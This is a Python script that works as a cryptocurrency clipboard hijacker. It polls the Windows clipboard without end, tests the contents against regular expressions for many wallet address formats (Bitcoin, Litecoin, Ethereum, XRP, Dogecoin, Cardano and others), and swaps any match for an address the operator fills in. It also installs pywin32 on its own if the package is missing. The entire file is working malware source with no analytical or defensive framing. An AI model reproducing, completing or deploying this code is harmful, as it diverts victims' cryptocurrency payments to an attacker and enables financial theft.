import re
import time
try:
    import win32clipboard # OpenClipboard, GetClipboardData, CloseClipboard, SetClipboardText,EmptyClipboard
except ImportError:
    import subprocess
    subprocess.run(
        "python -m pip install pywin32",
        shell=True
    )

class Clipboard:
    def __init__(self) -> None:
        walles_addres_change = "Enter The Wallet Addres" # add your wallet addres

        
        wallet_regex: dict[str, str] = {
                "BTC_LEGACY":
                    r"1[a-km-zA-HJ-NP-Z1-9]{25,34}",
        
                "BTC_P2SH":
                    r"3[a-km-zA-HJ-NP-Z1-9]{25,34}",
        
                "BTC_SEGWIT":
                    r"bc1q[ac-hj-np-z02-9]{11,71}",
        
                "BTC_TAPROOT":
                    r"bc1p[ac-hj-np-z02-9]{38,60}",
        
                "LTC":
                    r"[LM][a-km-zA-HJ-NP-Z1-9]{26,33}",
        
                "LTC_P2SH":
                    r"M[a-km-zA-HJ-NP-Z1-9]{26,33}",
        
                "LTC_SEGWIT":
                    r"ltc1[ac-hj-np-z02-9]{11,71}",
        
                "ETH_EVM":
                    r"0x[a-fA-F0-9]{40}",
        
                "METAMASK":
                    r"0x[a-fA-F0-9]{40}",
        
                "XRP":
                    r"r[1-9A-HJ-NP-Za-km-z]{24,34}",
        
                "XLM":
                    r"G[A-Z2-7]{55}",
        
                "DOGE":
                    r"D[5-9A-HJ-NP-U][1-9A-HJ-NP-Za-km-z]{32}",
        
                "BCH":
                    r"(?:bitcoincash:)?(?:q|p)[a-z0-9]{41}",
        
                "COSMOS":
                    r"cosmos1[ac-hj-np-z02-9]{38}",
        
                "BNB":
                    r"bnb1[ac-hj-np-z02-9]{38,59}",
        
                "ADA":
                    r"addr1[0-9a-z]{58,100}",
        
                "TRX":
                    r"T[1-9A-HJ-NP-Za-km-z]{33}",
        
                "AVAX":
                    r"(?:X|P)-avax1[ac-hj-np-z02-9]{38,58}",
            }
        while True:
            try:
                win32clipboard.OpenClipboard()
                data = win32clipboard.GetClipboardData()
                win32clipboard.CloseClipboard()
                data = str(data)
                for wallet_namen, regex in wallet_regex.items():
                    if re.fullmatch(regex, data) != None and data != walles_addres_change:
                        
                        print(wallet_namen)
                        win32clipboard.OpenClipboard()
                        win32clipboard.EmptyClipboard()
                        win32clipboard.SetClipboardText(walles_addres_change)
                        win32clipboard.CloseClipboard()
                        time.sleep(2)
            except Exception:
                time.sleep(2)
                continue
            
if __name__ == '__main__':
    done = Clipboard()